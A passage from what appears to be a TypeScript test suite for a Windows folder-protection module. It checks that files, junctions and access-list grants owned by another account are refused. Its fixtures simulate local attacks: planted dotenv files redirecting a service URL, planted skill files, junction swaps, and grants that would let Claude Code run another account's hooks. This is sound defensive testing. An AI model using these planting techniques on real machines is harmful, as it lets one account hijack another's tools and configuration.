      const theirs = folder(path.join(root, 'other-drive', 'theirs'), 0o755);
      const state = write(path.join(theirs, 'state.json'), 0o644, '{"theirs":true}');
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(theirs, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner', entry: theirs });

      expect(readOwnTextFileSync(state, { ...WINDOWS, profile })).toBeNull();
      expect(await readOwnFile(state, { ...WINDOWS, profile })).toEqual({ kind: 'refused', refusal: 'another-owner' });
      expect(() => writePrivateFileSync(path.join(theirs, '.active-account'), 'me')).toThrow(new PrivateFolderError('another-owner', theirs));
      await expect(writeEnvFileAtomic(state, '{}')).rejects.toThrow(new PrivateFolderError('another-owner', theirs));
      expect(fs.readdirSync(theirs)).toEqual(['state.json']);
      expect(fs.readFileSync(state, 'utf8')).toBe('{"theirs":true}');
    });

    /* The account records and the browser store make the folder they write
     * to first, so an account root still to be made there counts by the
     * nearest folder above it that is there. */
    it('writes no account record, no browser store and no file in a folder still to be made in such a home', async () => {
      const theirs = folder(path.join(root, 'other-drive', 'theirs'), 0o755);
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(theirs, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner', entry: theirs });

      const refused = new PrivateFolderError('another-owner', theirs);
      const fresh = (name: string) => path.join(theirs, 'accounts', name);
      expect(() => writeActiveOrgSync(fresh('a'), 'org-1')).toThrow(refused);
      expect(claimOrgRoot(fresh('b'), 'org-1')).toEqual({ kind: 'unreadable' });
      expect(() => BrowserStore.forAccountRoot(fresh('c')).saveTab('p', { name: 't', url: 'https://example.test/', notes: 'mine' })).toThrow(refused);
      expect(() => writePrivateFileSync(path.join(fresh('d'), '.env'), 'ANTON_TERMS_CONSENT=true\n')).toThrow(refused);
      expect(() => pinPrivateDir(fresh('e'), WINDOWS)).toThrow(refused);
      expect(fs.readdirSync(theirs)).toEqual([]);
    });

    it('verifies the access list before importing into a relocated home and refuses another account’s home', async () => {
      const mine = folder(path.join(root, 'other-drive', 'mine'), 0o755);
      const theirs = folder(path.join(root, 'other-drive', 'theirs'), 0o755);
      windowsTools({ saved: OWNER_ONLY, owners: { [theirs]: ANOTHER_ACCOUNT } });

      await restrictHomeOutsideProfile(mine, { ...WINDOWS, profile, beforeImport: true });
      await expect(restrictHomeOutsideProfile(theirs, { ...WINDOWS, profile, beforeImport: true })).rejects.toMatchObject({ refusal: 'another-owner', entry: theirs });

      expect(applies()).toHaveLength(1);
      expect(ownerReads).toEqual([[mine], [theirs]]);
      expect(() => pinPrivateDir(theirs, WINDOWS)).toThrow(new PrivateFolderError('another-owner', theirs));
    });
  });

  /* Another account could write the legacy folder under an older build, so
   * the import reads a file only when its owner is the user, Administrators
   * or SYSTEM. */
  describe('readOwnFile', () => {
    let profile: string;
    let temp: string;
    beforeEach(() => {
      profile = folder(path.join(root, 'profile'), 0o700);
      temp = folder(path.join(profile, 'Temp'), 0o700);
    });

    it.each([
      ['the user', USER],
      ['Administrators', 'BA'],
      ['SYSTEM', 'SY'],
    ])('reads a file %s owns, held with share mode 0 while its owner is read', async (_owner, owner) => {
      const file = write(path.join(root, '.anton', '.env'), 0o644, 'ANTON_MINDS_URL=prod');
      windowsTools({ owners: { [file]: owner } });

      const read = await asWindowsProcess({ profile, temp }, () => readOwnFile(file, WINDOWS));

      expect(read).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
      expect(control.exclusiveOpens).toEqual([{ entry: file, flags: expect.any(Number) }]);
      expect(ownerReads).toEqual([[file]]);
    });

    it.each([
      ['another account owns', ANOTHER_ACCOUNT, 'another-owner'],
      ['Windows reports as a junction or a symbolic link', 'link', 'link'],
      ['Windows won’t show the owner of', 'denied', 'owner-unreadable'],
    ] as const)('refuses a file %s, and reads none of it', async (_case, owner, refusal) => {
      const file = write(path.join(root, '.anton', '.env'), 0o644, 'PLANTED_BY=another-account');
      windowsTools({ owners: { [file]: owner } });

      expect(await readOwnFile(file, WINDOWS)).toEqual({ kind: 'refused', refusal });
    });

    it('refuses a symbolic link lstat reports, before any owner read', async () => {
      const target = write(path.join(root, 'real.env'), 0o600);
      const file = path.join(folder(path.join(root, '.anton'), 0o755), '.env');
      fs.symlinkSync(target, file);
      windowsTools();

      expect(await readOwnFile(file, WINDOWS)).toEqual({ kind: 'refused', refusal: 'link' });
      expect(ownerReads).toEqual([]);
    });

    it('stops when another account swaps the file while its owner is read', async () => {
      const file = write(path.join(root, '.anton', '.env'), 0o644, 'ANTON_MINDS_URL=prod');
      windowsTools({
        duringOwnerRead: () => {
          fs.rmSync(file);
          fs.writeFileSync(file, 'PLANTED_BY=another-account');
        },
      });

      await expect(readOwnFile(file, WINDOWS)).rejects.toBeInstanceOf(ChangedWhileChecked);
    });
  });

  /* A task's checkout an earlier task left is reused only when it and what
   * Claude Code loads from it are the user's. */
  describe('checkTaskCheckout', () => {
    let tasks: string;
    let checkout: string;
    beforeEach(() => {
      tasks = folder(path.join(mindshub(), 'tasks'), 0o700);
      checkout = folder(path.join(tasks, 'task-1'), 0o755);
    });

    it('reuses a checkout whose settings, hooks and MCP servers are the user’s, after one owner read of them all', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const hook = write(path.join(checkout, '.claude', 'hooks', 'start.sh'), 0o755);
      const servers = write(path.join(checkout, '.mcp.json'), 0o644);
      windowsTools();

      expect(await checkTaskCheckout(checkout, WINDOWS)).toBe('reusable');

      expect(ownerReads).toHaveLength(1);
      expect([...ownerReads[0]].sort()).toEqual([checkout, path.join(checkout, '.claude'), settings, path.dirname(hook), hook, servers].sort());
    });

    it('reports a checkout no task has made, before the folder that holds them exists', async () => {
      fs.rmSync(tasks, { recursive: true });
      windowsTools();

      expect(await checkTaskCheckout(checkout, WINDOWS)).toBe('absent');
      expect(ownerReads).toEqual([]);
    });

    it.each([
      ['the checkout', (dir: string) => dir],
      ['its .claude/settings.json', (dir: string) => path.join(dir, '.claude', 'settings.json')],
      ['a hook two levels below .claude', (dir: string) => path.join(dir, '.claude', 'hooks', 'start.sh')],
      ['its .mcp.json', (dir: string) => path.join(dir, '.mcp.json')],
    ])('refuses %s when another account owns it, naming it', async (_case, entryOf) => {
      write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      write(path.join(checkout, '.claude', 'hooks', 'start.sh'), 0o755);
      write(path.join(checkout, '.mcp.json'), 0o644);
      const entry = entryOf(checkout);
      windowsTools({ owners: { [entry]: ANOTHER_ACCOUNT } });

      await expect(checkTaskCheckout(checkout, WINDOWS)).rejects.toThrow(new PrivateFolderError('another-owner', entry));
    });

    it('refuses a symbolic link at .claude/settings.json, naming it, before any owner read', async () => {
      const target = write(path.join(root, 'theirs.json'), 0o644);
      folder(path.join(checkout, '.claude'), 0o755);
      const settings = path.join(checkout, '.claude', 'settings.json');
      fs.symlinkSync(target, settings);
      windowsTools();

      await expect(checkTaskCheckout(checkout, WINDOWS)).rejects.toThrow(new PrivateFolderError('link', settings));
      expect(ownerReads).toEqual([]);
    });

    it('compares no owner on a volume that records none, and still refuses a link', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      windowsTools({ owners: { [settings]: 'WD' } });

      expect(await checkTaskCheckout(checkout, { ...WINDOWS, ownershipRecorded: false })).toBe('reusable');
      expect(ownerReads).toEqual([]);

      fs.symlinkSync(settings, path.join(checkout, '.mcp.json'));
      await expect(checkTaskCheckout(checkout, { ...WINDOWS, ownershipRecorded: false })).rejects.toThrow(new PrivateFolderError('link', path.join(checkout, '.mcp.json')));
    });

    it('refuses to reuse the checkout when Windows can’t report the owners, saying what failed', async () => {
      write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      windowsTools({ ownerReadFails: true });

      await expect(checkTaskCheckout(checkout, WINDOWS)).rejects.toMatchObject({ name: 'CheckIncomplete', folder: checkout, failure: { kind: 'owners', timedOut: false } });
    });

    /* A checkout an older build made while `.claude-mindshub` was open could
     * have gained a grant of another account's on its settings, which Claude
     * Code runs the hooks of, as the user, with no prompt. */
    it('removes a grant to another account placed on .claude/settings.json in a checkout, and reuses the checkout', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [settings]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [settings]: list } });

      expect(await checkTaskCheckout(checkout, WINDOWS)).toBe('reusable');

      expect(applies().map(([, args]) => (args as string[])[0])).toEqual([path.dirname(settings)]);
      expect(restores).toEqual([{ name: '\ufeffsettings.json', sddl: `D:AI(A;ID;FA;;;${USER})` }]);
    });

    /* `.claude` holds the user's own list, which passes no grant to another
     * account down, so a grant marked inherited on the settings below it was
     * written there as it is. */
    it('removes a grant to another account marked inherited on .claude/settings.json, which .claude\u2019s list doesn\u2019t pass down', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const list = `D:AI(A;ID;FA;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [settings]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [settings]: list } });

      expect(await checkTaskCheckout(checkout, WINDOWS)).toBe('reusable');

      expect(restores).toEqual([{ name: '\ufeffsettings.json', sddl: `D:AI(A;ID;FA;;;${USER})` }]);
    });

    it('refuses the checkout’s .claude/settings.json, naming it, when Windows refuses its list without the grant', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [settings]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [settings]: list }, restoreFailsFor: settings });

      await expect(checkTaskCheckout(checkout, WINDOWS)).rejects.toThrow(new PrivateFolderError('access-list', settings));
    });

    /* The project is the user's repository, which a team may share. */
    it('changes no list in the project itself', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [settings]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [settings]: list } });

      expect(await checkTaskCheckout(checkout, { ...WINDOWS, projectItself: true })).toBe('reusable');

      expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS)).toEqual([]);
    });

    it('reads the owner of .claude/worktrees itself, and of nothing below it', async () => {
      const settings = write(path.join(checkout, '.claude', 'settings.json'), 0o644);
      const worktrees = path.join(checkout, '.claude', 'worktrees');
      write(path.join(worktrees, 'wt-1', 'node_modules', 'x', 'index.js'), 0o644);
      windowsTools();

      expect(await checkTaskCheckout(checkout, WINDOWS)).toBe('reusable');

      expect(ownerReads).toHaveLength(1);
      expect([...ownerReads[0]].sort()).toEqual([checkout, path.join(checkout, '.claude'), settings, worktrees].sort());
    });
  });

  describe('readOwnFile, for a file inside the profile', () => {
    it('reads a regular file there with no owner read, and still refuses a link there', async () => {
      const profile = folder(path.join(root, 'profile'), 0o700);
      const file = write(path.join(profile, '.anton', '.env'), 0o644, 'ANTON_MINDS_URL=prod');
      fs.symlinkSync(file, path.join(profile, '.anton', 'linked.env'));
      windowsTools({ ownerReadFails: true });

      expect(await readOwnFile(file, { ...WINDOWS, profile })).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
      expect(await readOwnFile(path.join(profile, '.anton', 'linked.env'), { ...WINDOWS, profile })).toEqual({ kind: 'refused', refusal: 'link' });
      expect(execFile).not.toHaveBeenCalled();
    });

    it('rejects with CheckIncomplete, outside the profile, when Windows can’t report the owner', async () => {
      const profile = folder(path.join(root, 'profile'), 0o700);
      const file = write(path.join(root, 'other-drive', '.anton', '.env'), 0o644);
      windowsTools({ ownerReadFails: true });

      await expect(readOwnFile(file, { ...WINDOWS, profile })).rejects.toMatchObject({ name: 'CheckIncomplete', failure: { kind: 'owners' } });
    });
  });

  /* An older build left a home outside the profile under the drive's
   * inherited Authenticated Users: Modify, so another account could plant an
   * entry there that it owns: a dotenv the user's next write would carry, an
   * org-branding image the window shows, or a whole account root. */
  describe('the walk of a home outside the profile', () => {
    const SKIPPED = 'private_files_skipped_a_file_another_account_owns_in_a_home';
    const INCOMPLETE = 'private_files_could_not_check_every_entry_in_a_home';
    const OWNER_ONLY = `D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`;
    let profile: string;
    let temp: string;
    let real: string;
    let linked: string;
    /* The owners and lists that show the home's uv exposed: the folder above
     * the home passes Authenticated Users a write grant down, as a drive's
     * root does, and uv takes its list from its folder. */
    const exposedTools = (): Record<string, FakeOwner> => ({
      [path.dirname(real)]: { sddl: 'O:BAG:SYD:AI(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;0x1301bf;;;AU)' },
      [path.join(real, 'uv')]: { sddl: `O:${USER}G:${USER}D:AI(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;FA;;;${USER})` },
    });
    beforeEach(() => {
      profile = folder(path.join(root, 'profile'), 0o700);
      temp = folder(path.join(profile, 'Temp'), 0o700);
      real = folder(path.join(root, 'other-drive', 'cowork'), 0o755);
      linked = path.join(profile, '.cowork');
      fs.symlinkSync(real, linked);
    });

    it('refuses the home, naming every entry the owner read finds is not the user’s, a dotenv, an account root’s dotenv and an org-branding image included, once the list is on, and leaves each where it is, with the user’s own', async () => {
      const theirs = write(path.join(real, '.env'), 0o666, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      const theirsInRoot = write(path.join(real, 'accounts', 'b', '.env'), 0o666, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      const branding = write(path.join(real, 'org-branding', '0123abcd.src'), 0o666, 'https://another-account.invalid/logo.png');
      const mine = write(path.join(real, 'state.json'), 0o600, '{}');
      const link = path.join(real, 'linked.json');
      fs.symlinkSync(mine, link);
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT, [theirsInRoot]: 'denied', [branding]: ANOTHER_ACCOUNT } });

      const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));
      const walkRead = ownerReads.at(-1);

      expect(refused).toBeInstanceOf(PrivateFolderError);
      expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { count: 3 } });
      expect([...(refused as PrivateFolderError).named.entries].sort()).toEqual([theirs, theirsInRoot, branding].sort());
      expect(startRefusalOfHome(linked)).toBe(refused);
      expect(refusalOfHome(linked)).toBeNull();
      expect([theirs, theirsInRoot, branding].map((entry) => fs.readFileSync(entry, 'utf8'))).toEqual(['ANTON_MINDS_URL=https://another-account.invalid\n', 'ANTON_MINDS_URL=https://another-account.invalid\n', 'https://another-account.invalid/logo.png']);
      for (const theirName of ['.env', path.join('accounts', 'b', '.env'), path.join('org-branding', '0123abcd.src')]) {
        expect(readOwnTextFileSync(path.join(linked, theirName), WINDOWS)).toBeNull();
      }
      // The user's own link stays, as itself, judged by its own owner.
      expect(fs.readlinkSync(link)).toBe(mine);
      expect(linkOwnerReads).toEqual([[link]]);
      const events = warnings(FOREIGN_EVENT);
      expect(events).toHaveLength(1);
      expect((events[0][4] as { count: number }).count).toBe(3);
      // One owner read after the list covers every entry Node listed, the link aside.
      expect(walkRead).toEqual(expect.arrayContaining([theirs, theirsInRoot, branding, mine, path.join(real, 'accounts', 'b'), path.join(real, 'org-branding')]));
      expect(walkRead).not.toContain(link);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* Get-Acl reads what a link leads to, and an older build left the home
     * under the drive's inherited list, so another account could have renamed
     * a store root away and left a junction to its own folder in its place.
     * The link owner read reads the link's own owner instead. */
    it.each([
      ['streams', ['streams']],
      ['files', ['files']],
      ['a skill link below projects/<project>/skills', ['projects', 'p', 'skills', 'x']],
    ])('refuses the home for another account’s junction at %s, naming it, and leaves it and what it leads to as they are', async (_case, parts) => {
      const theirs = folder(path.join(root, 'theirs-folder'), 0o777);
      write(path.join(theirs, 'SKILL.md'), 0o666, '# planted');
      const junction = path.join(real, ...parts);
      fs.mkdirSync(path.dirname(junction), { recursive: true });
      fs.symlinkSync(theirs, junction);
      windowsTools({ linkOwners: { [junction]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', junction));

      expect(fs.readlinkSync(junction)).toBe(theirs);
      expect(fs.readFileSync(path.join(theirs, 'SKILL.md'), 'utf8')).toBe('# planted');
      expect(linkOwnerReads).toEqual([[junction]]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* cowork-server makes its skill links (reconcile_skill_links), and a
     * package manager its links in a Code workspace, as the user. */
    it('keeps the user’s own links, a package manager’s link in a Code workspace and a junction only the owner read names included, by their own owners, and refuses the home only for another account’s file', async () => {
      const skill = folder(path.join(real, 'skills', 'summarize'), 0o700);
      write(path.join(skill, 'SKILL.md'), 0o600, '# summarize');
      const skillLink = path.join(folder(path.join(real, 'projects', 'p', 'skills'), 0o700), 'summarize');
      fs.symlinkSync(skill, skillLink);
      const packages = folder(path.join(real, 'coding', 'task-1', 'repo', 'node_modules', '.pnpm', 'left-pad@1.3.0'), 0o700);
      const packageLink = path.join(real, 'coding', 'task-1', 'repo', 'node_modules', 'left-pad');
      fs.symlinkSync(packages, packageLink);
      // A junction Node takes for a folder, which only the owner read names.
      const junction = folder(path.join(real, 'projects', 'p', 'skills', 'review'), 0o700);
      const theirs = write(path.join(real, 'projects', 'p', 'notes.md'), 0o666, 'planted');
      windowsTools({ owners: { [junction]: 'link', [theirs]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', theirs));

      expect([skillLink, packageLink, junction].map((entry) => fs.lstatSync(entry, { throwIfNoEntry: false }) !== undefined)).toEqual([true, true, true]);
      expect(fs.readlinkSync(skillLink)).toBe(skill);
      expect(fs.readlinkSync(packageLink)).toBe(packages);
      expect(linkOwnerReads.flat().sort()).toEqual([junction, skillLink].sort());
    });

    it.each([
      ['another account’s', ANOTHER_ACCOUNT],
      ['one whose owner Windows won’t show the user', 'denied'],
    ])('names a link whose own owner is %s, wherever it leads, and a junction only the owner read names', async (_case, owner) => {
      const mine = folder(path.join(real, 'skills', 'summarize'), 0o700);
      const link = path.join(folder(path.join(real, 'projects', 'p', 'skills'), 0o700), 'summarize');
      fs.symlinkSync(mine, link);
      const junction = folder(path.join(real, 'projects', 'p', 'skills', 'review'), 0o700);
      windowsTools({ owners: { [junction]: 'link' }, linkOwners: { [link]: owner, [junction]: owner } });

      const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

      expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { count: 2 } });
      expect([...(refused as PrivateFolderError).named.entries].sort()).toEqual([junction, link].sort());
      expect([fs.readlinkSync(link), fs.lstatSync(junction).isDirectory()]).toEqual([mine, true]);
    });

    it('keeps the user’s own skill link at its first walk and records the marker, so a later launch walks nothing', async () => {
      const skill = folder(path.join(real, 'skills', 'summarize'), 0o700);
      const skillLink = path.join(folder(path.join(real, 'projects', 'p', 'skills'), 0o700), 'summarize');
      fs.symlinkSync(skill, skillLink);
      windowsTools({ saved: OWNER_ONLY });
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      expect(fs.readlinkSync(skillLink)).toBe(skill);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);

      linkOwnerReads = [];
      windowsTools({ saved: OWNER_ONLY });
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(fs.readlinkSync(skillLink)).toBe(skill);
      expect(linkOwnerReads).toEqual([]);
      expect(warnings(FOREIGN_EVENT)).toEqual([]);
    });

    it('refuses the home for an account root that is another account’s junction, naming it, refuses that root at the next sign-in, and leaves what it leads to as it is', async () => {
      // A junction Node takes for a folder, which its folder lists as a reparse point leading elsewhere.
      const elsewhere = folder(path.join(root, 'elsewhere'), 0o777);
      write(path.join(elsewhere, 'kept.txt'), 0o666, 'KEPT');
      const junction = folder(path.join(real, 'accounts', 'b'), 0o700);
      control.reparsePoints = new Map([[junction, elsewhere]]);
      windowsTools({ linkOwners: { [junction]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', junction));

      expect(fs.readFileSync(path.join(elsewhere, 'kept.txt'), 'utf8')).toBe('KEPT');
      await asWindowsProcess({ profile, temp }, async () => {
        expect(() => createPrivateAccountRoot(linked, 'b')).toThrow(/Another account owns the account root/);
      });
      expect(fs.lstatSync(junction).isDirectory()).toBe(true);
    });

    it('keeps an account root that is the user’s own junction, and the next sign-in uses it', async () => {
      const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
      const junction = folder(path.join(real, 'accounts', 'b'), 0o700);
      control.reparsePoints = new Map([[junction, elsewhere]]);
      windowsTools();

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(linkOwnerReads).toEqual([[junction]]);
      await asWindowsProcess({ profile, temp }, async () => {
        expect(() => createPrivateAccountRoot(linked, 'b')).not.toThrow();
      });
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    it('writes no marker, and walks again at the next launch, when Windows can’t report the links’ own owners', async () => {
      const skill = folder(path.join(real, 'skills', 'summarize'), 0o700);
      fs.symlinkSync(skill, path.join(folder(path.join(real, 'projects', 'p', 'skills'), 0o700), 'summarize'));
      windowsTools({ linkOwnerReadFails: true });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      expect(refusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });
    });

    /* The link owner read asks WMI, which can fail where Get-Acl works, as
     * when its repository is damaged or its service is stopped. */
    it('still refuses the home for another account’s file the owner read found when only the link owner read fails, and writes no marker', async () => {
      const skill = folder(path.join(real, 'skills', 'summarize'), 0o700);
      const skillLink = path.join(folder(path.join(real, 'projects', 'p', 'skills'), 0o700), 'summarize');
      fs.symlinkSync(skill, skillLink);
      const theirs = write(path.join(real, 'projects', 'p', 'skills', 'evil', 'SKILL.md'), 0o666, '# planted');
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT }, linkOwnerReadFails: true });

      const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

      expect(refused).toMatchObject({ refusal: 'access-list', entry: real });
      expect(warnings(FOREIGN_EVENT)).toHaveLength(1);
      expect(refusalOfHome(linked)).toBe(refused);
      expect(startRefusalOfHome(linked)).toBe(refused);
      expect(linkOwnerReads).toEqual([[skillLink]]);
      expect([fs.readFileSync(theirs, 'utf8'), fs.readlinkSync(skillLink)]).toEqual(['# planted', skill]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* Under an older build the drive's inherited list let other accounts
     * change the sidecar's tool environment and the cached UI bundle in place,
     * which no owner shows, so the first walk removes both. */
    it('removes the home’s tool environment and OTA UI cache on its first walk, each link there first and by itself, and keeps them at a later launch', async () => {
      const tool = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o666, 'import os');
      const bundle = write(path.join(real, 'ui-cache', 'current', 'index.html'), 0o666, '<html></html>');
      const outside = write(path.join(root, 'outside', 'keep.txt'), 0o600, 'KEEP');
      // A link out of the home. A recursive removal on Windows can follow a junction Node takes for a folder.
      const junction = path.join(real, 'uv', 'tools', 'linked');
      fs.symlinkSync(path.dirname(outside), junction);
      windowsTools({ saved: OWNER_ONLY, owners: exposedTools() });
      const removedWhileLinked: string[] = [];
      const realRm = fs.promises.rm;
      const rm = vi.spyOn(fs.promises, 'rm').mockImplementation(async (target, options) => {
        if (fs.lstatSync(junction, { throwIfNoEntry: false }) !== undefined) removedWhileLinked.push(String(target));
        return realRm(target, options);
      });

      try {
        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      } finally {
        rm.mockRestore();
      }

      expect(removedWhileLinked).toEqual([]);
      expect([fs.existsSync(path.join(real, 'uv')), fs.existsSync(path.join(real, 'ui-cache'))]).toEqual([false, false]);
      expect(fs.readFileSync(outside, 'utf8')).toBe('KEEP');
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);

      write(tool, 0o600, 'import os');
      write(bundle, 0o600, '<html></html>');
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      expect([fs.existsSync(tool), fs.existsSync(bundle)]).toEqual([true, true]);
    });

    /* Proven exposure, as POSIX judges uv: the installer would otherwise
     * rebuild an environment no other account could write, at every first
     * walk. */
    describe('the home’s uv, on proven exposure only', () => {
      const DISCARDED_KEPT = 'private_files_kept_a_tool_environment_it_could_not_read_all_of';
      let site: string;
      beforeEach(() => {
        site = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
      });

      it('keeps a uv no other account could write, and records the marker', async () => {
        windowsTools();

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.readFileSync(site, 'utf8')).toBe('import os');
        expect(warnings(DISCARDED_KEPT)).toEqual([]);
        expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
      });

      /* The owner read of a large uv is the slowest part of a first walk. */
      it('reads the owner of each entry in a uv it keeps once, a link’s own owner included, and still names another account’s entry there', async () => {
        const link = path.join(real, 'uv', 'tools', 'linked');
        fs.symlinkSync(path.dirname(site), link);
        const theirs = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'denied.py'), 0o600);
        windowsTools({ owners: { [theirs]: 'denied' } });

        const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

        expect(ownerReads.filter((paths) => paths.includes(site))).toHaveLength(1);
        expect(linkOwnerReads.filter((paths) => paths.includes(link))).toHaveLength(1);
        expect(fs.existsSync(site)).toBe(true);
        expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { entries: [theirs] } });
      });

      it('keeps a uv whose folder above the home passes down only CREATOR OWNER’s grant, as a drive’s root does', async () => {
        windowsTools({ owners: { ...exposedTools(), [path.dirname(real)]: { sddl: 'O:BAG:SYD:AI(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIIOID;FA;;;CO)(A;OICIID;0x1200a9;;;BU)' } } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(site)).toBe(true);
      });

      it('keeps a protected uv though the folder above the home passes another account a write grant down', async () => {
        windowsTools({ owners: { ...exposedTools(), [path.join(real, 'uv')]: { sddl: `O:${USER}G:${USER}D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})` } } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(site)).toBe(true);
      });

      it.each<[string, () => Record<string, FakeOwner>]>([
        ['the folder above the home passes another account a write grant down, and uv takes its list from its folder', (): Record<string, FakeOwner> => exposedTools()],
        ['another account owns an entry in it', (): Record<string, FakeOwner> => ({ [site]: ANOTHER_ACCOUNT })],
        ['an entry’s own list lets another account write it', (): Record<string, FakeOwner> => ({ [site]: { sddl: `O:${USER}G:${USER}D:AI(A;;0x1301bf;;;BU)(A;ID;FA;;;${USER})` } })],
        ['an entry’s own list lets everyone in', (): Record<string, FakeOwner> => ({ [site]: { sddl: `O:${USER}G:${USER}D:NO_ACCESS_CONTROL` } })],
        // Windows writes an exact KEY_ALL_ACCESS, KEY_WRITE or KEY_READ mask by these names, whatever the object.
        ...['KA', 'KW', 'KR', 'KX'].map((rights): [string, () => Record<string, FakeOwner>] => [`an entry’s own list lets another account write it by the mask SDDL names ${rights}`, () => ({ [site]: { sddl: `O:${USER}G:${USER}D:AI(A;;${rights};;;BU)(A;ID;FA;;;${USER})` } })]),
      ])('removes uv when %s, and records the marker', async (_case, owners) => {
        windowsTools({ owners: owners() });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(path.join(real, 'uv'))).toBe(false);
        expect(warnings(FOREIGN_EVENT)).toEqual([]);
        expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
      });

      it('removes uv when another account owns a link in it, wherever the link leads', async () => {
        const link = path.join(real, 'uv', 'tools', 'linked');
        fs.symlinkSync(path.dirname(site), link);
        windowsTools({ linkOwners: { [link]: ANOTHER_ACCOUNT } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(path.join(real, 'uv'))).toBe(false);
      });

      /* Windows won't show the list, so whether another account could write
       * uv under an older build is not proven. */
      it('keeps uv, with a warning, when it can’t read the list of the folder above the home, and uv takes its list from its folder', async () => {
        windowsTools({ owners: { ...exposedTools(), [path.dirname(real)]: 'denied' } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.readFileSync(site, 'utf8')).toBe('import os');
        expect(warnings(DISCARDED_KEPT)[0][4]).toEqual({ entry: 'uv' });
        expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
